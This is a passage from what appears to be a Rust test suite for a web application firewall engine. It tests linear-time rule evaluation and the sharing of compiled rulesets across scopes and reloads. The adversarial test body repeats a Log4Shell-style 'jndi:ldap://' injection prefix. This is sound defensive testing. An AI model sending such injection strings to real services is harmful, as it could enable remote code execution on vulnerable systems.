        " ".repeat(16_384),
        "1=".repeat(16_384),
        "jndi:ldap://".repeat(1_024)
    );

    let start = Instant::now();
    let eval = crs_strict.evaluate(
        &RequestInspectionInput {
            method: "POST",
            uri: "/api/v1/ingest",
            host: Some("api.example.com"),
            user_agent: Some("Mozilla/5.0"),
            body: Some(adversarial_body.as_bytes()),
            content_length: Some(adversarial_body.len() as u64),
            ..RequestInspectionInput::default()
        },
        5,
    );
    let elapsed = start.elapsed();

    assert!(eval.threshold_exceeded);
    assert!(
        elapsed < Duration::from_millis(250),
        "expected linear-time < 250ms evaluation on ~77KiB adversarial payload, took {elapsed:?}"
    );
    Ok(())
}

#[test]
fn waf_engine_deduplicates_and_reuses_arc_crs_across_scopes_and_reloads() -> TestResult {
    let mut cfg = NginoraConfig::default();
    cfg.http.waf = Some(WafConfig {
        mode: WafMode::Block,
        mode_explicit: true,
        ruleset: WafRuleset::CrsCore,
        exclude_rules: vec![942_100, 941_100],
        ..WafConfig::default()
    });

    // Server 0 shares http-level CRS; locations test canonical exclude_rules dedup + distinct ruleset
    let loc_same_unsorted = LocationConfig {
        pattern: "/api/a".to_owned(),
        waf: Some(WafConfig {
            mode: WafMode::Block,
            mode_explicit: true,
            ruleset: WafRuleset::CrsCore,
            exclude_rules: vec![941_100, 942_100, 942_100],
            ..WafConfig::default()
        }),
        ..LocationConfig::default()
    };
    let loc_strict = LocationConfig {
        pattern: "/api/strict".to_owned(),
        waf: Some(WafConfig {
            mode: WafMode::Block,
            mode_explicit: true,
            ruleset: WafRuleset::CrsStrict,
            ..WafConfig::default()
        }),
        ..LocationConfig::default()
    };
    cfg.http.servers = vec![
        ServerConfig {
            server_names: vec!["one.example.test".to_owned()],
            locations: vec![loc_same_unsorted, loc_strict],
            ..ServerConfig::default()
        },
        ServerConfig {
            server_names: vec!["two.example.test".to_owned()],
            locations: vec![LocationConfig {
                pattern: "/api/b".to_owned(),
                ..LocationConfig::default()
            }],
            ..ServerConfig::default()
        },
    ];

    let overlay = RuntimeOverlay::default();
    let engine1 = WafEngine::compile(&cfg, &overlay, None)?;

    let p_global = engine1.global_policy();
    let p_s0 = engine1.policy_for(0, None);
    let p_s0_l0 = engine1.policy_for(0, Some(0));
    let p_s0_l1_strict = engine1.policy_for(0, Some(1));
    let p_s1 = engine1.policy_for(1, None);
    let p_s1_l0 = engine1.policy_for(1, Some(0));

    // Identical (ruleset, canonical exclude_rules) MUST share exact Arc<CrsRuleSet>
    assert!(Arc::ptr_eq(&p_global.crs, &p_s0.crs));
    assert!(Arc::ptr_eq(&p_global.crs, &p_s0_l0.crs));
    assert!(Arc::ptr_eq(&p_global.crs, &p_s1.crs));
    assert!(Arc::ptr_eq(&p_global.crs, &p_s1_l0.crs));

    // Distinct ruleset MUST NOT share Arc<CrsRuleSet>
    assert!(!Arc::ptr_eq(&p_global.crs, &p_s0_l1_strict.crs));

    // Tier-1 reload MUST reuse Arc<CrsRuleSet> pointers from `prev`
    let engine2 = WafEngine::compile(&cfg, &overlay, Some(&engine1))?;
    assert!(Arc::ptr_eq(&p_global.crs, &engine2.global_policy().crs));
    assert!(Arc::ptr_eq(
        &p_s0_l0.crs,
        &engine2.policy_for(0, Some(0)).crs
    ));
    assert!(Arc::ptr_eq(
        &p_s0_l1_strict.crs,
        &engine2.policy_for(0, Some(1)).crs
    ));

    // Changing custom_rules MUST invalidate cached Arc<CrsRuleSet> and recompile fresh
    let custom_rule = CustomRuleSpec {
        id: 990_001,
        category: RuleCategory::Custom,
        severity: CrsSeverity::Critical,
        paranoia_level: 1,
        targets: RuleTargets::URI,
        description: "test custom rule".to_owned(),
        anchors: vec!["/forbidden-custom".to_owned()],
        pattern: r"/forbidden-custom".to_owned(),
    };
    let engine3 = WafEngine::compile_with_extensions(
        &cfg,
        &overlay,
        &[custom_rule],
        AsnAcl::default(),
        None,
        Some(&engine2),
    )?;
    assert!(!Arc::ptr_eq(
        &engine2.global_policy().crs,
        &engine3.global_policy().crs
    ));
    assert!(Arc::ptr_eq(
        &engine3.global_policy().crs,
        &engine3.policy_for(1, Some(0)).crs
    ));

    Ok(())
}
